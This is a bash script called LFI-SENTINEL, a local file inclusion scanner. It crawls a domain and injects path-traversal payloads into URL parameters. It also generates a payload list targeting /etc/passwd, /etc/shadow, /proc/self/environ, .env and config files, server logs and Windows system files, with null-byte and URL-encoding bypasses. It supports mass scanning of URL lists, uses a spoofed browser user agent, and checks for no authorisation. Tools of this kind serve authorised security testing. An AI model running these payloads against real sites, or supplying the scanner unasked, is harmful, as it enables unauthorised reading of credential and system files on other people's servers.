#!/usr/bin/env bash
# ╔══════════════════════════════════════════════════════════════════════════╗
#  LFI-SENTINEL v3.0  ─  Advanced Local File Inclusion Framework
#  Author  : DharmendraStm
#  GitHub  : https://github.com/DharmendraStm
#  License : MIT
# ╚══════════════════════════════════════════════════════════════════════════╝
#
#  USAGE:
#    ./lfi_scanner.sh [MODE] [OPTIONS]
#
#  MODES:
#    single    Scan a single URL
#    mass      Scan a list of URLs
#    crawl     Crawl a domain then scan discovered URLs
#    smart     Smart parameter injection on a URL
#    gen       Generate a default payload list
#
#  GLOBAL OPTIONS:
#    -h, --help         Show this help
#    -v, --version      Print version and exit
#    -V, --verbose      Verbose output
#    -q, --quiet        Suppress non-essential output
#    -o, --output DIR   Custom output directory
#    -t, --threads N    Parallel threads (default: 10)
#    -T, --timeout N    Request timeout in seconds (default: 8)
#    -p, --payloads F   Payload file path
#    -u, --url URL      Target URL
#    -l, --list FILE    URL list file
#    -d, --depth N      Crawl depth (default: 2)
#        --no-color     Disable colored output
#        --no-internet  Skip internet connectivity check
#
#  EXAMPLES:
#    ./lfi_scanner.sh single -u "https://target.com/page.php?file=" -p payloads.txt
#    ./lfi_scanner.sh mass   -l urls.txt -p payloads.txt -t 20
#    ./lfi_scanner.sh crawl  -u "https://target.com" -d 3 -p payloads.txt
#    ./lfi_scanner.sh smart  -u "https://site.com/page.php?id=1&lang=en" -p payloads.txt
#    ./lfi_scanner.sh gen
# ══════════════════════════════════════════════════════════════════════════

set -euo pipefail
IFS=$'\n\t'

# ── Version ──────────────────────────────────────────────────────────────────
readonly VERSION="3.0.0"
readonly TOOL_NAME="LFI-SENTINEL"
readonly AUTHOR="DharmendraStm"
readonly GITHUB="https://github.com/DharmendraStm"

# ── Defaults ──────────────────────────────────────────────────────────────────
THREADS=10
TIMEOUT=8
CRAWL_DEPTH=2
VERBOSE=false
QUIET=false
NO_COLOR=false
OUTPUT_DIR=""
PAYLOAD_FILE=""
TARGET_URL=""
URL_LIST=""
MODE=""

# ── Runtime counters (not readonly – mutated during scan) ─────────────────────
TOTAL_TESTED=0
TOTAL_VULN=0

# ── Color Palette ─────────────────────────────────────────────────────────────
_init_colors(){
  if [[ "$NO_COLOR" == true ]] || [[ ! -t 1 ]]; then
    NC="" RED="" GREEN="" ORANGE="" BLUE="" BLUE2="" PINK=""
    GRAY="" YELLOW="" CG="" CP="" CPO="" CN="" CNC="" BOLD=""
    DIM="" RESET=""
  else
    NC='\033[0m'
    RED='\033[1;38;5;196m'
    GREEN='\033[1;38;5;40m'
    ORANGE='\033[1;38;5;202m'
    BLUE='\033[1;38;5;33m'
    BLUE2='\033[1;38;5;32m'
    PINK='\033[1;38;5;213m'
    GRAY='\033[1;38;5;244m'
    YELLOW='\033[1;38;5;214m'
    CG='\033[1;38;5;87m'
    CP='\033[1;38;5;221m'
    CPO='\033[1;38;5;205m'
    CN='\033[1;38;5;247m'
    CNC='\033[1;38;5;51m'
    BOLD='\033[1m'
    DIM='\033[2m'
    RESET='\033[0m'
  fi
}

# ── Logging helpers ───────────────────────────────────────────────────────────
log_info()    { [[ "$QUIET" == false ]] && echo -e "${CNC}[~]${NC} $*"; }
log_ok()      { [[ "$QUIET" == false ]] && echo -e "${GREEN}[✓]${NC} $*"; }
log_warn()    { echo -e "${YELLOW}[!]${NC} $*" >&2; }
log_err()     { echo -e "${RED}[✗]${NC} $*" >&2; }
log_vuln()    { echo -e "${RED}[VULN]${NC} ${CP}$*${NC}"; }
log_safe()    { [[ "$VERBOSE" == true ]] && echo -e "${GREEN}[SAFE]${NC} ${GRAY}$*${NC}"; }
log_verbose() { [[ "$VERBOSE" == true ]] && echo -e "${DIM}[DBG]${NC} $*"; }
log_section() { [[ "$QUIET" == false ]] && echo -e "\n${BOLD}${BLUE}━━━ $* ━━━${NC}\n"; }

# ── Progress bar ──────────────────────────────────────────────────────────────
_progress_bar(){
  local current=$1 total=$2 width=40
  [[ "$QUIET" == true ]] && return
  [[ $total -eq 0 ]] && return
  local pct=$(( current * 100 / total ))
  local filled=$(( current * width / total ))
  local empty=$(( width - filled ))
  local bar
  bar=$(printf '%*s' "$filled" '' | tr ' ' '█')
  bar+=$(printf '%*s' "$empty"  '' | tr ' ' '░')
  printf "\r  ${BLUE}[${CG}%s${BLUE}]${NC} ${YELLOW}%3d%%${NC} ${CN}(%d/%d)${NC}" \
    "$bar" "$pct" "$current" "$total"
  [[ $current -eq $total ]] && echo ""
}

# ── Spinner ───────────────────────────────────────────────────────────────────
_spin(){
  local pid=$1 msg="${2:-Working...}"
  local sp='⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏'
  local i=0
  [[ "$QUIET" == true ]] && { wait "$pid"; return; }
  while kill -0 "$pid" 2>/dev/null; do
    printf "\r  ${YELLOW}%s${NC} %s" "${sp:$((i % ${#sp})):1}" "$msg"
    sleep 0.1
    ((i++))
  done
  printf "\r  ${GREEN}✓${NC} %-60s\n" "$msg"
}

# ── Banner ────────────────────────────────────────────────────────────────────
banner(){
  [[ "$QUIET" == true ]] && return
  echo -e "${RED}"
  cat << 'BANNER'
  ╔═══════════════════════════════════════════════════════════════════════╗
  ║                                                                       ║
  ║    ██╗     ███████╗██╗      ███████╗███████╗███╗   ██╗████████╗      ║
  ║    ██║     ██╔════╝██║      ██╔════╝██╔════╝████╗  ██║╚══██╔══╝      ║
  ║    ██║     █████╗  ██║█████╗███████╗█████╗  ██╔██╗ ██║   ██║         ║
  ║    ██║     ██╔══╝  ██║╚════╝╚════██║██╔══╝  ██║╚██╗██║   ██║         ║
  ║    ███████╗██║     ██║      ███████║███████╗██║ ╚████║   ██║         ║
  ║    ╚══════╝╚═╝     ╚═╝      ╚══════╝╚══════╝╚═╝  ╚═══╝   ╚═╝         ║
  ║                                                                       ║
BANNER
  echo -e "  ║${CP}         LFI-SENTINEL v${VERSION}  ─  Advanced LFI Framework${RED}             ║"
  echo -e "  ║${YELLOW}                    Author : ${CNC}${AUTHOR}${RED}                            ║"
  echo -e "  ║${GRAY}                   ${GITHUB}${RED}              ║"
  echo -e "${RED}  ╚═══════════════════════════════════════════════════════════════════════╝${NC}\n"
}

# ── Help ──────────────────────────────────────────────────────────────────────
show_help(){
  banner
  echo -e "${BOLD}${CNC}USAGE${NC}"
  echo -e "  $0 ${YELLOW}<mode>${NC} [options]\n"
  echo -e "${BOLD}${CNC}MODES${NC}"
  printf "  ${CG}%-10s${NC} %s\n" "single" "Scan a single URL with a payload list"
  printf "  ${CG}%-10s${NC} %s\n" "mass"   "Scan multiple URLs from a file"
  printf "  ${CG}%-10s${NC} %s\n" "crawl"  "Crawl a domain then auto-scan discovered URLs"
  printf "  ${CG}%-10s${NC} %s\n" "smart"  "Smart per-parameter injection on a URL"
  printf "  ${CG}%-10s${NC} %s\n" "gen"    "Generate a default payload list (lfi_payloads.txt)"
  echo ""
  echo -e "${BOLD}${CNC}OPTIONS${NC}"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-h, --help"       "Show this help message"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-v, --version"    "Print version and exit"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-V, --verbose"    "Verbose / debug output"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-q, --quiet"      "Suppress non-essential output"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-u, --url URL"    "Target URL"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-l, --list FILE"  "File containing list of URLs"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-p, --payloads F" "Payload list file"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-o, --output DIR" "Output directory (default: auto-generated)"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-t, --threads N"  "Concurrent threads (default: 10)"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-T, --timeout N"  "Request timeout seconds (default: 8)"
  printf "  ${YELLOW}%-22s${NC} %s\n" "-d, --depth N"    "Crawl depth (default: 2)"
  printf "  ${YELLOW}%-22s${NC} %s\n" "--no-color"       "Disable colored output"
  printf "  ${YELLOW}%-22s${NC} %s\n" "--no-internet"    "Skip internet connectivity check"
  echo ""
  echo -e "${BOLD}${CNC}EXAMPLES${NC}"
  echo -e "  ${DIM}# Single URL scan${NC}"
  echo -e "  $0 single -u 'https://target.com/page.php?file=' -p payloads.txt\n"
  echo -e "  ${DIM}# Mass scan with 20 threads${NC}"
  echo -e "  $0 mass -l urls.txt -p payloads.txt -t 20\n"
  echo -e "  ${DIM}# Crawl and scan to depth 3${NC}"
  echo -e "  $0 crawl -u 'https://target.com' -d 3 -p payloads.txt\n"
  echo -e "  ${DIM}# Smart parameter injection${NC}"
  echo -e "  $0 smart -u 'https://site.com/page.php?id=1&lang=en' -p payloads.txt\n"
  echo -e "  ${DIM}# Generate payload list then scan${NC}"
  echo -e "  $0 gen && $0 single -u 'https://target.com/page.php?file=' -p lfi_payloads.txt\n"
}

show_version(){
  echo -e "${CG}${TOOL_NAME}${NC} version ${YELLOW}${VERSION}${NC} by ${CP}${AUTHOR}${NC}"
}

# ── Argument Parser ───────────────────────────────────────────────────────────
parse_args(){
  [[ $# -eq 0 ]] && show_help && exit 0

  # extract mode if first arg is not a flag
  if [[ "${1:-}" != -* ]]; then
    MODE="$1"
    shift
  fi

  while [[ $# -gt 0 ]]; do
    case "$1" in
      -h|--help)        show_help; exit 0 ;;
      -v|--version)     show_version; exit 0 ;;
      -V|--verbose)     VERBOSE=true ;;
      -q|--quiet)       QUIET=true ;;
      --no-color)       NO_COLOR=true ;;
      --no-internet)    SKIP_INTERNET=true ;;
      -u|--url)         TARGET_URL="${2:?'--url requires a value'}"; shift ;;
      -l|--list)        URL_LIST="${2:?'--list requires a value'}"; shift ;;
      -p|--payloads)    PAYLOAD_FILE="${2:?'--payloads requires a value'}"; shift ;;
      -o|--output)      OUTPUT_DIR="${2:?'--output requires a value'}"; shift ;;
      -t|--threads)     THREADS="${2:?'--threads requires a value'}"; shift ;;
      -T|--timeout)     TIMEOUT="${2:?'--timeout requires a value'}"; shift ;;
      -d|--depth)       CRAWL_DEPTH="${2:?'--depth requires a value'}"; shift ;;
      *)
        # If no mode was set yet, treat this as mode
        if [[ -z "$MODE" ]]; then
          MODE="$1"
        else
          log_err "Unknown option: $1  (use --help for usage)"
          exit 1
        fi
        ;;
    esac
    shift
  done
}

# ── Input Validation ──────────────────────────────────────────────────────────
validate_url(){
  local url="$1"
  if ! echo "$url" | grep -qP '^https?://[^\s/$.?#].[^\s]*$'; then
    log_err "Invalid URL: '$url'"
    return 1
  fi
  return 0
}

validate_file(){
  local f="$1" label="${2:-File}"
  if [[ -z "$f" ]]; then
    log_err "$label path is required."
    return 1
  fi
  if [[ ! -f "$f" ]]; then
    log_err "$label not found: '$f'"
    return 1
  fi
  if [[ ! -r "$f" ]]; then
    log_err "$label is not readable: '$f'"
    return 1
  fi
  return 0
}

validate_int(){
  local val="$1" name="$2" min="${3:-1}" max="${4:-9999}"
  if ! [[ "$val" =~ ^[0-9]+$ ]] || (( val < min || val > max )); then
    log_err "$name must be an integer between $min and $max (got: '$val')"
    return 1
  fi
  return 0
}

# ── Dependency Check ──────────────────────────────────────────────────────────
check_deps(){
  local missing=()
  for dep in curl grep sed awk python3; do
    command -v "$dep" &>/dev/null || missing+=("$dep")
  done
  if [[ ${#missing[@]} -gt 0 ]]; then
    log_err "Missing dependencies: ${missing[*]}"
    echo -e "${YELLOW}  Install with: sudo apt install ${missing[*]}${NC}"
    exit 1
  fi
  log_verbose "All dependencies satisfied."
}

# ── Internet Check ────────────────────────────────────────────────────────────
check_internet(){
  [[ "${SKIP_INTERNET:-false}" == true ]] && return
  log_info "Checking internet connectivity…"
  if ! curl -sf --max-time 4 -o /dev/null "https://dns.google" 2>/dev/null; then
    log_err "No internet connection detected. Use --no-internet to skip this check."
    exit 1
  fi
  log_ok "Internet connectivity OK"
}

# ── Setup Output Directory ────────────────────────────────────────────────────
setup_output(){
  if [[ -z "$OUTPUT_DIR" ]]; then
    OUTPUT_DIR="lfi_results_$(date +%Y%m%d_%H%M%S)"
  fi
  mkdir -p "$OUTPUT_DIR"

  VULN_FILE="$OUTPUT_DIR/vulnerable.txt"
  LOG_FILE="$OUTPUT_DIR/scan.log"
  CRAWLED_FILE="$OUTPUT_DIR/crawled_urls.txt"
  ERROR_FILE="$OUTPUT_DIR/errors.log"

  touch "$VULN_FILE" "$LOG_FILE" "$CRAWLED_FILE" "$ERROR_FILE"

  # Write log header
  {
    echo "# LFI-SENTINEL v${VERSION} by ${AUTHOR}"
    echo "# Scan started: $(date -Iseconds)"
    echo "# Mode: $MODE"
    echo "# Target: ${TARGET_URL:-${URL_LIST:-'(see crawled_urls.txt)'}}"
  } >> "$LOG_FILE"

  log_ok "Output directory: ${YELLOW}$OUTPUT_DIR/${NC}"
}

# ── URL Normalizer ────────────────────────────────────────────────────────────
normalize_url(){
  local url="${1%/}"
  # Ensure scheme
  if [[ "$url" != http://* ]] && [[ "$url" != https://* ]]; then
    url="https://${url}"
  fi
  echo "$url"
}

# ── LFI Signatures ───────────────────────────────────────────────────────────
readonly -a LFI_SIGS=(
  "root:x:"
  "bin:x:"
  "daemon:x:"
  "nobody:x:"
  "\[boot loader\]"
  "\[extensions\]"
  "for 16-bit app support"
  "\[fonts\]"
  "PHP Warning"
  "include_path"
  "open_basedir"
  "Warning: include"
  "Warning: require"
  "failed to open stream"
  "No such file or directory"
  "DOCUMENT_ROOT"
  "PATH_INFO"
  "/etc/passwd"
)

# ── Build test URL by injecting payload into parameters ──────────────────────
_build_test_url(){
  local url="$1" payload="$2"
  if echo "$url" | grep -qP '\?[^=]+='; then
    python3 - "$url" "$payload" << 'PYEOF'
import sys, urllib.parse
url = sys.argv[1]
payload = sys.argv[2]
try:
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    new_params = {k: [payload] for k in params}
    new_query = urllib.parse.urlencode(new_params, doseq=True)
    print(parsed._replace(query=new_query).geturl())
except Exception as e:
    print(url, file=sys.stderr)
    sys.exit(1)
PYEOF
  else
    echo "${url}${payload}"
  fi
}

# ── Single LFI Test ───────────────────────────────────────────────────────────
test_lfi_url(){
  local url="$1" payload="$2"
  local test_url
  test_url=$(_build_test_url "$url" "$payload") || return 1

  local response
  response=$(curl -sk \
    --max-time "$TIMEOUT" \
    --max-redirs 3 \
    -A "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0" \
    -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
    -H "Accept-Language: en-US,en;q=0.5" \
    -H "Connection: keep-alive" \
    "$test_url" 2>>"$ERROR_FILE") || return 1

  for sig in "${LFI_SIGS[@]}"; do
    if echo "$response" | grep -qP "$sig" 2>/dev/null; then
      {
        echo "[VULNERABLE] $test_url"
        echo "  Signature : $sig"
        echo "  Timestamp : $(date -Iseconds)"
        echo "  Snippet   :"
        echo "$response" | grep -P "$sig" | head -3 | sed 's/^/    /'
        echo "---"
      } >> "$VULN_FILE"

      log_vuln "$test_url"
      echo -e "     ${GRAY}Signature: ${YELLOW}$sig${NC}"
      echo "[VULN] $test_url | sig=$sig" >> "$LOG_FILE"
      ((TOTAL_VULN++)) || true
      return 0
    fi
  done

  log_safe "$test_url"
  log_verbose "  payload: $payload"
  return 1
}

# ── Scan a list of URLs against a payload file ────────────────────────────────
scan_url_list(){
  local url_file="$1" payload_file="$2"

  local url_count payload_count
  url_count=$(grep -cP '^\s*[^#\s]' "$url_file" 2>/dev/null || echo 0)
  payload_count=$(grep -cP '^\s*[^#\s]' "$payload_file" 2>/dev/null || echo 0)
  local total=$(( url_count * payload_count ))

  log_section "LFI Scan"
  log_info "URLs     : ${YELLOW}$url_count${NC}"
  log_info "Payloads : ${YELLOW}$payload_count${NC}"
  log_info "Total    : ${YELLOW}$total${NC} requests"
  echo ""

  local current=0
  while IFS= read -r url || [[ -n "$url" ]]; do
    url="${url//[$'\t\r\n ']}"          # trim whitespace
    [[ -z "$url" || "$url" == \#* ]] && continue

    [[ "$QUIET" == false ]] && \
      echo -e "${BLUE}┌─[${NC}URL${BLUE}]${NC} $url"

    while IFS= read -r payload || [[ -n "$payload" ]]; do
      payload="${payload//[$'\t\r\n']}"
      [[ -z "$payload" || "$payload" == \#* ]] && continue

      ((TOTAL_TESTED++)) || true
      ((current++))   || true
      _progress_bar "$current" "$total"

      test_lfi_url "$url" "$payload" || true
    done < "$payload_file"

    [[ "$QUIET" == false ]] && echo -e "${BLUE}└─────────────────────────────────────${NC}\n"
  done < "$url_file"
}

# ── Web Crawler ───────────────────────────────────────────────────────────────
crawl(){
  local base_url
  base_url=$(normalize_url "$1")
  local depth="${2:-$CRAWL_DEPTH}"
  local domain
  domain=$(echo "$base_url" | grep -oP 'https?://[^/]+')

  log_section "Web Crawler"
  log_info "Target  : ${YELLOW}$base_url${NC}"
  log_info "Depth   : ${YELLOW}$depth${NC}"
  log_info "Domain  : ${YELLOW}$domain${NC}"
  echo ""

  declare -A visited
  local queue=("$base_url")
  local current_depth=0

  while [[ ${#queue[@]} -gt 0 && $current_depth -lt $depth ]]; do
    local next_queue=()
    for url in "${queue[@]}"; do
      [[ -n "${visited[$url]:-}" ]] && continue
      visited["$url"]=1

      log_verbose "Fetching: $url"

      local html
      html=$(curl -sk \
        --max-time "$TIMEOUT" \
        --max-redirs 3 \
        -A "Mozilla/5.0 (compatible; LFI-Sentinel/${VERSION}; +${GITHUB})" \
        "$url" 2>>"$ERROR_FILE" || true)
      [[ -z "$html" ]] && continue

      local links
      links=$(echo "$html" | \
        grep -oP '(href|src|action)="[^"#]*"' 2>/dev/null | \
        grep -oP '"[^"]*"' | tr -d '"' | \
        grep -vP '^(#|mailto:|javascript:|tel:)' || true)

      while IFS= read -r link; do
        [[ -z "$link" ]] && continue
        local full_url
        if   [[ "$link" == http*  ]]; then full_url="$link"
        elif [[ "$link" == //*    ]]; then full_url="https:${link}"
        elif [[ "$link" == /*     ]]; then full_url="${domain}${link}"
        else                               full_url="${base_url%/}/${link#./}"
        fi

        # Stay in scope
        [[ "$full_url" != *"$domain"* ]] && continue
        [[ -n "${visited[$full_url]:-}" ]] && continue

        next_queue+=("$full_url")

        # Only save URLs that have GET parameters worth testing
        if echo "$full_url" | grep -qP '\?[^=]+='; then
          if ! grep -qF "$full_url" "$CRAWLED_FILE" 2>/dev/null; then
            echo "$full_url" >> "$CRAWLED_FILE"
            echo -e "  ${CG}[FOUND]${NC} $full_url"
          fi
        fi
      done <<< "$links"
    done
    queue=("${next_queue[@]}")
    ((current_depth++)) || true
  done

  local count
  count=$(wc -l < "$CRAWLED_FILE" 2>/dev/null || echo 0)
  echo ""
  log_ok "Crawling complete. Found ${YELLOW}$count${GREEN} injectable URLs."
}

# ── Summary ───────────────────────────────────────────────────────────────────
summary(){
  local safe=$(( TOTAL_TESTED - TOTAL_VULN ))
  echo ""
  echo -e "${RED}╔══════════════════════════════════════════╗${NC}"
  echo -e "${RED}║          SCAN SUMMARY                    ║${NC}"
  echo -e "${RED}╠══════════════════════════════════════════╣${NC}"
  echo -e "${RED}║${NC}  Mode        : ${YELLOW}$MODE${NC}"
  echo -e "${RED}║${NC}  Total Tests : ${YELLOW}$TOTAL_TESTED${NC}"
  echo -e "${RED}║${NC}  Vulnerable  : ${RED}$TOTAL_VULN${NC}"
  echo -e "${RED}║${NC}  Safe        : ${GREEN}$safe${NC}"
  echo -e "${RED}║${NC}  Output Dir  : ${CNC}$OUTPUT_DIR/${NC}"
  echo -e "${RED}╚══════════════════════════════════════════╝${NC}"

  if [[ $TOTAL_VULN -gt 0 ]]; then
    echo ""
    echo -e "${RED}[!] Vulnerable URLs saved to: ${YELLOW}$VULN_FILE${NC}"
    echo ""
    grep '^\[VULNERABLE\]' "$VULN_FILE" 2>/dev/null || true
  else
    echo ""
    log_ok "No vulnerabilities found."
  fi

  # finalize log
  {
    echo "# Scan ended: $(date -Iseconds)"
    echo "# Total tested: $TOTAL_TESTED  |  Vulnerable: $TOTAL_VULN"
  } >> "$LOG_FILE"
}

# ── Generate Default Payload List ─────────────────────────────────────────────
generate_payloads(){
  local outfile="${1:-lfi_payloads.txt}"
  cat > "$outfile" << 'PAYLOADS'
# ── Basic Unix ──────────────────────────────────────────────
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/issue
/etc/motd
/etc/fstab
/etc/group
/etc/os-release
# ── Directory Traversal ─────────────────────────────────────
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
../../../../../../../../../etc/passwd
../../../../../../../../../../etc/passwd
# ── Null-byte & Encoding ────────────────────────────────────
/etc/passwd%00
../etc/passwd%00
..%2Fetc%2Fpasswd
..%2F..%2Fetc%2Fpasswd
..%2F..%2F..%2Fetc%2Fpasswd
..%2F..%2F..%2F..%2Fetc%2Fpasswd
..%252Fetc%252Fpasswd
%2F%2F%2Fetc%2Fpasswd
....//etc/passwd
....\/etc/passwd
# ── Process & Kernel ────────────────────────────────────────
/proc/self/environ
/proc/self/cmdline
/proc/version
/proc/net/tcp
/proc/net/fib_trie
# ── Web Server Logs ─────────────────────────────────────────
/var/log/apache2/access.log
/var/log/apache/access.log
/var/log/apache2/error.log
/var/log/auth.log
/var/log/syslog
/var/log/mail.log
/var/log/nginx/access.log
/var/log/nginx/error.log
# ── PHP / Web Config ────────────────────────────────────────
/var/www/html/index.php
/var/www/html/config.php
/var/www/html/.env
/etc/php.ini
/usr/local/lib/php.ini
/etc/apache2/apache2.conf
/usr/local/apache2/conf/httpd.conf
/usr/local/etc/apache22/httpd.conf
# ── Windows ─────────────────────────────────────────────────
/windows/win.ini
/windows/system32/drivers/etc/hosts
c:\windows\win.ini
c:\windows\system32\drivers\etc\hosts
../windows/win.ini
../../windows/win.ini
../../../windows/win.ini
../../../../windows/win.ini
PAYLOADS
  log_ok "Payload list generated: ${YELLOW}$outfile${NC}"
  echo -e "${CN}  $(wc -l < "$outfile") payloads written (comments excluded from count).${NC}"
}

# ── Interactive prompt helper ─────────────────────────────────────────────────
_prompt(){
  local var_name="$1" prompt="$2" default="${3:-}"
  local input
  if [[ -n "$default" ]]; then
    echo -e -n "${YELLOW}  ${prompt} ${GRAY}[default: $default]${NC}: "
  else
    echo -e -n "${YELLOW}  ${prompt}${NC}: "
  fi
  read -r input
  input="${input:-$default}"
  printf -v "$var_name" '%s' "$input"
}

# ╔══════════════════════════════════════════════════════════════════════════╗
#  MODES
# ╚══════════════════════════════════════════════════════════════════════════╝

# ── single ────────────────────────────────────────────────────────────────────
mode_single(){
  log_section "Single URL Scan"

  # Interactive fallback
  if [[ -z "$TARGET_URL" ]]; then
    _prompt TARGET_URL "Target URL (e.g. https://target.com/page.php?file=)" ""
  fi
  if [[ -z "$PAYLOAD_FILE" ]]; then
    _prompt PAYLOAD_FILE "Payload file path" "lfi_payloads.txt"
  fi

  validate_url "$TARGET_URL"   || exit 1
  validate_file "$PAYLOAD_FILE" "Payload file" || exit 1
  validate_int "$TIMEOUT"  "Timeout" 1 60   || exit 1

  TARGET_URL=$(normalize_url "$TARGET_URL")
  setup_output

  local payload_count
  payload_count=$(grep -cP '^\s*[^#\s]' "$PAYLOAD_FILE" 2>/dev/null || echo 0)
  log_info "Testing ${YELLOW}$payload_count${NC} payloads against ${YELLOW}$TARGET_URL${NC}"
  echo ""

  local i=0
  while IFS= read -r payload || [[ -n "$payload" ]]; do
    payload="${payload//[$'\t\r\n']}"
    [[ -z "$payload" || "$payload" == \#* ]] && continue
    ((TOTAL_TESTED++)) || true
    ((i++))
    _progress_bar "$i" "$payload_count"
    test_lfi_url "$TARGET_URL" "$payload" || true
  done < "$PAYLOAD_FILE"

  summary
}

# ── mass ──────────────────────────────────────────────────────────────────────
mode_mass(){
  log_section "Mass URL Scan"

  if [[ -z "$URL_LIST" ]]; then
    _prompt URL_LIST "URL list file path" ""
  fi
  if [[ -z "$PAYLOAD_FILE" ]]; then
    _prompt PAYLOAD_FILE "Payload file path" "lfi_payloads.txt"
  fi

  validate_file "$URL_LIST"    "URL list"     || exit 1
  validate_file "$PAYLOAD_FILE" "Payload file" || exit 1
  validate_int "$THREADS" "Threads" 1 100     || exit 1

  setup_output
  scan_url_list "$URL_LIST" "$PAYLOAD_FILE"
  summary
}

# ── crawl ─────────────────────────────────────────────────────────────────────
mode_crawl(){
  log_section "Crawl + Auto LFI Scan"

  if [[ -z "$TARGET_URL" ]]; then
    _prompt TARGET_URL "Target domain (e.g. https://target.com)" ""
  fi
  if [[ -z "$PAYLOAD_FILE" ]]; then
    _prompt PAYLOAD_FILE "Payload file path" "lfi_payloads.txt"
  fi

  validate_url "$TARGET_URL"    || exit 1
  validate_file "$PAYLOAD_FILE" "Payload file" || exit 1
  validate_int "$CRAWL_DEPTH" "Crawl depth" 1 10 || exit 1

  TARGET_URL=$(normalize_url "$TARGET_URL")
  setup_output

  crawl "$TARGET_URL" "$CRAWL_DEPTH"

  local count
  count=$(grep -cP '^\s*[^#\s]' "$CRAWLED_FILE" 2>/dev/null || echo 0)

  if [[ "$count" -eq 0 ]]; then
    log_warn "No injectable URLs found by crawler."
    log_info "Falling back to base URL…"
    echo "$TARGET_URL" > "$CRAWLED_FILE"
  fi

  scan_url_list "$CRAWLED_FILE" "$PAYLOAD_FILE"
  summary
}

# ── smart ─────────────────────────────────────────────────────────────────────
mode_smart(){
  log_section "Smart Parameter Injection"

  if [[ -z "$TARGET_URL" ]]; then
    _prompt TARGET_URL "URL with parameters (e.g. https://site.com/page.php?id=1&lang=en)" ""
  fi
  if [[ -z "$PAYLOAD_FILE" ]]; then
    _prompt PAYLOAD_FILE "Payload file path" "lfi_payloads.txt"
  fi

  validate_url "$TARGET_URL"    || exit 1
  validate_file "$PAYLOAD_FILE" "Payload file" || exit 1

  TARGET_URL=$(normalize_url "$TARGET_URL")

  if ! echo "$TARGET_URL" | grep -qP '\?[^=]+='; then
    log_warn "URL does not appear to contain GET parameters. Proceeding anyway."
  fi

  setup_output
  log_info "Injecting payloads into each parameter of: ${YELLOW}$TARGET_URL${NC}"
  echo ""

  local payload_count i=0
  payload_count=$(grep -cP '^\s*[^#\s]' "$PAYLOAD_FILE" 2>/dev/null || echo 0)

  while IFS= read -r payload || [[ -n "$payload" ]]; do
    payload="${payload//[$'\t\r\n']}"
    [[ -z "$payload" || "$payload" == \#* ]] && continue
    ((TOTAL_TESTED++)) || true
    ((i++))
    _progress_bar "$i" "$payload_count"
    test_lfi_url "$TARGET_URL" "$payload" || true
  done < "$PAYLOAD_FILE"

  summary
}

# ── gen ───────────────────────────────────────────────────────────────────────
mode_gen(){
  local outfile="${TARGET_URL:-lfi_payloads.txt}"  # reuse -u flag as filename if provided
  [[ "$outfile" == http* ]] && outfile="lfi_payloads.txt"
  generate_payloads "$outfile"
}

# ════════════════════════════════════════════════════════════════════════════
#  ENTRY POINT
# ════════════════════════════════════════════════════════════════════════════
main(){
  SKIP_INTERNET=false
  parse_args "$@"
  _init_colors

  [[ "$QUIET" == false ]] && banner

  check_deps
  [[ "$SKIP_INTERNET" == false ]] && check_internet

  case "$MODE" in
    single) mode_single ;;
    mass)   mode_mass   ;;
    crawl)  mode_crawl  ;;
    smart)  mode_smart  ;;
    gen)    mode_gen    ;;
    "")
      log_err "No mode specified. Use --help for usage."
      exit 1
      ;;
    *)
      log_err "Unknown mode: '$MODE'. Valid modes: single, mass, crawl, smart, gen"
      exit 1
      ;;
  esac
}

main "$@"
